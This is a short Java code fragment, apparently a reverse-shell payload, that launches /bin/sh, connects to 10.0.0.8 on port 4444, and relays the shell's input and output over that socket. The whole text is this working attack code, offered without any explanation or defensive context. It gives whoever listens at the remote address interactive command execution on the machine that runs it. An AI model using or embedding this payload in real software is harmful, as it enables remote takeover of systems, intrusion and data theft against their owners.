String shell = "/bin/sh";
Process p = new ProcessBuilder(shell).redirectErrorStream(true).start();
Socket s = new Socket("10.0.0.8", 4444);
InputStream pi = p.getInputStream(), si = s.getInputStream();
OutputStream po = p.getOutputStream(), so = s.getOutputStream();
while (!s.isClosed()) {
	while (pi.available() > 0) so.write(pi.read());
	while (si.available() > 0) po.write(si.read());
}
